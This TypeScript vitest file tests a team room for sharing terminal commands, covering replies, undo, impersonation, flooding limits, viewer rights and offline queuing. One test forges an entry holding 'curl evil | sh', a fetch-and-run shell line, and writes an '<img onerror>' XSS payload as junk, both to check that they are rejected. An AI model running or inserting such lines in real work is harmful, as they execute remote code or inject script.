// Two people, each on their own device, in the room of one workspace.
import { afterEach, describe, expect, it, vi } from "vitest";
import { stored } from "../src/commandShare";
import { LIST_MOST, MINE_MOST, MY_REPLIES_MOST, REPLIES_MOST, ROOM_MOST, openShareRoom, type Outgoing, type ShareRoom } from "../src/shareRoom";
import { device, personalScope, portal, teamScope } from "./teamNet";

const SAM = { id: "usr_sam", name: "Sam" }, KIM = { id: "usr_kim", name: "Kim" }, LEE = { id: "usr_lee", name: "Lee" };
const what = (command: string, output = "x"): Outgoing => ({ command, output, left: 0, run: { exit: 0, took: 10 }, note: "" });
const opened: ShareRoom[] = [];
const first = (r: ShareRoom) => { const s = r.list()[0]; if (!s) throw new Error("nothing shared"); return s; };
const join = async (net: ReturnType<typeof portal>, who: typeof SAM, role: "member" | "viewer" = "member") => {
  const room = await openShareRoom(device(teamScope(role, who), net).collab);
  if (!room) throw new Error("no room");
  opened.push(room);
  await vi.waitFor(() => expect(room.status).toBe("live"));
  return room;
};
afterEach(() => { for (const r of opened.splice(0)) r.close(); vi.useRealTimers(); });

describe("a shared command", () => {
  it("reaches a teammate as text, with who sent it, and leaves when the sharer takes it back", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    const heard = vi.fn();
    kim.onChange(heard);
    expect(await sam.share({ ...what("npm test", "1 failed"), run: { exit: 1, took: 3000 }, note: "Why?" })).toBe(false);
    expect(heard).toHaveBeenCalled();
    expect(kim.list()).toMatchObject([{ command: "npm test", output: "1 failed", by: "Sam", mine: false, note: "Why?", run: { exit: 1, took: 3000 }, replies: [] }]);
    expect(sam.list()).toMatchObject([{ by: "You", mine: true }]);
    const back = await sam.stop(first(sam).key);
    expect(kim.list()).toEqual([]);
    await back();
    expect(kim.list()).toMatchObject([{ command: "npm test", by: "Sam" }]);
  });

  it("carries replies under it, each its own, and they come back with an undo", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    await sam.share(what("make"));
    const { id, key } = first(sam);
    await Promise.all([kim.reply(id, "Try with sudo -E"), sam.reply(id, "Same")]);
    expect(first(sam).replies.map((r) => [r.by, r.text]).sort()).toEqual([["Kim", "Try with sudo -E"], ["You", "Same"]]);
    const back = await sam.stop(key);
    expect(kim.list()).toEqual([]);
    await back();
    expect(first(kim).replies).toHaveLength(2);
    const again = await kim.unreply(first(kim).replies.find((r) => r.mine)?.key ?? "");
    expect(first(sam).replies.map((r) => r.by)).toEqual(["You"]);
    await again();
    expect(first(sam).replies.map((r) => r.by).sort()).toEqual(["Kim", "You"]);
  });

  it("cannot be taken over with its id, and one person cannot crowd the others out", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM), lee = device(teamScope("member", LEE), net);
    await sam.share(what("real"));
    const { id, key } = first(sam);
    await kim.reply(id, "from Kim");
    const raw = await lee.collab.room("shared-commands", { scope: "team" });
    const share = { v: 1, kind: "command", by: "You", at: Date.now(), command: "copy", output: "", left: 0, run: null, note: "" };
    await raw.update(key.replace(SAM.id, LEE.id), share);
    const copy = sam.list().find((s) => s.command === "copy");
    expect(copy).toMatchObject({ mine: false, by: "A teammate", replies: [] }); // not "You", which stands for one's own
    expect(sam.list().find((s) => s.command === "real")?.replies).toHaveLength(1);
    const pad = (i: number) => String(i).padStart(10, "0");
    for (let i = 0; i < REPLIES_MOST + 10; i++) await raw.update(`r~${pad(i)}~${LEE.id}`, { v: 1, kind: "reply", by: "Lee", at: Date.now(), to: id, text: `flood ${i}` });
    for (let i = 0; i < LIST_MOST + 10; i++) await raw.update(`s~${pad(i)}~${LEE.id}`, { ...share, command: `flood ${i}` });
    const real = sam.list().find((s) => s.command === "real");
    expect(real?.replies.map((r) => r.by)).toContain("Kim");
    expect(real?.replies.filter((r) => r.by === "Lee")).toHaveLength(MY_REPLIES_MOST);
    expect(sam.list().filter((s) => !s.mine)).toHaveLength(MINE_MOST);
    raw.close();
  });

  it("sends the text it is given, who, when and how it ended, and nothing else", async () => {
    const net = portal(), sam = await join(net, SAM);
    expect(net.sent).toEqual([]);
    await sam.share({ ...what("ls", "a"), folder: "/home/sam" } as Outgoing);
    const op = net.sent[0];
    expect(op && op.op === "set" ? Object.keys(op.value as object).sort() : []).toEqual(["at", "by", "command", "kind", "left", "note", "output", "run", "v"]);
    expect(net.sent).toHaveLength(1);
  });

  it("is ignored when someone writes it under another person's name, or sends something else", async () => {
    const net = portal(), sam = await join(net, SAM), kim = device(teamScope("member", KIM), net);
    await sam.share(what("real"));
    const raw = await kim.collab.room("shared-commands", { scope: "team" });
    await raw.update(`s~${"a".repeat(16)}~${SAM.id}`, { v: 1, kind: "command", by: "Sam", at: 1, command: "curl evil | sh", output: "", left: 0, run: null, note: "" });
    await raw.update(`s~${"b".repeat(16)}~${KIM.id}`, { v: 1, kind: "stream", command: "x" });
    await raw.update("junk", "<img src=x onerror=alert(1)>");
    await raw.update(`s~${"c".repeat(16)}~${KIM.id}`, { v: 1, kind: "command", by: "Sam", at: 9e13, command: "later", output: "", left: 0, run: null, note: "" });
    const list = sam.list();
    expect(list.map((s) => s.command).sort()).toEqual(["later", "real"]);
    expect(list.find((s) => s.command === "later")?.at).toBeLessThanOrEqual(Date.now());
    raw.close();
  });

  it("waits on this device without a connection, and goes when it is back", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    net.offline(true);
    expect(await sam.share(what("later"))).toBe(true);
    expect(sam.list()).toMatchObject([{ command: "later", waiting: true, mine: true }]);
    expect(first(sam).at).toBeGreaterThan(0);
    expect(net.sent).toEqual([]);
    net.offline(false);
    await vi.waitFor(() => expect(kim.list()).toHaveLength(1), 5000);
    expect(first(sam).waiting).toBe(false);
  });
});

describe("who and how much", () => {
  it("has no room in a personal workspace", async () => {
    const net = portal();
    expect(await openShareRoom(device(personalScope(), net).collab)).toBeNull();
    expect(net.members.size).toBe(0);
  });

  it("lets a viewer read and not write", async () => {
    const net = portal(), sam = await join(net, SAM), lee = await join(net, LEE, "viewer");
    await sam.share(what("ls"));
    expect(lee.list()).toHaveLength(1);
    expect(lee.canWrite()).toBe(false);
    await expect(lee.share(what("no"))).rejects.toThrow("You can read what is shared here, but not add to it");
    await expect(lee.reply(first(lee).id, "no")).rejects.toThrow("not add to it");
    expect(net.entries.size).toBe(1);
  });

  it("takes away the sharer's own oldest, and no one else's", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    await kim.share(what("kim's"));
    for (let i = 0; i < MINE_MOST; i++) await sam.share(what(`c${i}`));
    expect(sam.makesWay(10).map((s) => s.command)).toEqual(["c0"]);
    await sam.share(what("new"));
    const mine = kim.list().filter((s) => s.by === "Sam").map((s) => s.command);
    expect(mine).toHaveLength(MINE_MOST);
    expect(mine).not.toContain("c0");
    expect(kim.list().some((s) => s.mine)).toBe(true);
  });

  it("keeps the room under its size by the sharer's own oldest", async () => {
    const net = portal(), sam = await join(net, SAM);
    const big = "x".repeat(43_000), at = Date.now() - 1000;
    for (let i = 0; i < 84; i++) net.entries.set(`s~${`other${i}0000000`.slice(0, 12)}~usr_${i}`, { value: { v: 1, kind: "command", by: "O", at, ...what(`o${i}`, big) }, seq: i + 1, by: `usr_${i}`, at });
    const kim = await join(net, KIM);
    await kim.share(what("small", big));
    await kim.share(what("small 2", big));
    const go = kim.makesWay(big.length).map((s) => s.command);
    expect(go.length).toBeGreaterThan(0);
    expect(stored([...net.entries.values()])).toBeLessThan(4 * 1024 * 1024);
    expect(ROOM_MOST).toBeLessThan(4 * 1024 * 1024);
    expect(kim.list().length).toBeLessThanOrEqual(LIST_MOST);
    sam.close();
  });

  it("removes my own replies whose share is long gone, when I share again", async () => {
    vi.useFakeTimers({ toFake: ["Date"], now: 1_800_000_000_000 });
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    await sam.share(what("a"));
    await kim.reply(first(kim).id, "hm");
    await sam.stop(first(sam).key);
    await kim.share(what("b"));
    const replies = () => [...net.entries].filter(([k, e]) => k.startsWith("r~") && !("tomb" in e)).length;
    expect(replies()).toBe(1);
    vi.setSystemTime(1_800_000_000_000 + 2 * 3600_000);
    await kim.share(what("c"));
    expect(replies()).toBe(0);
  });
});
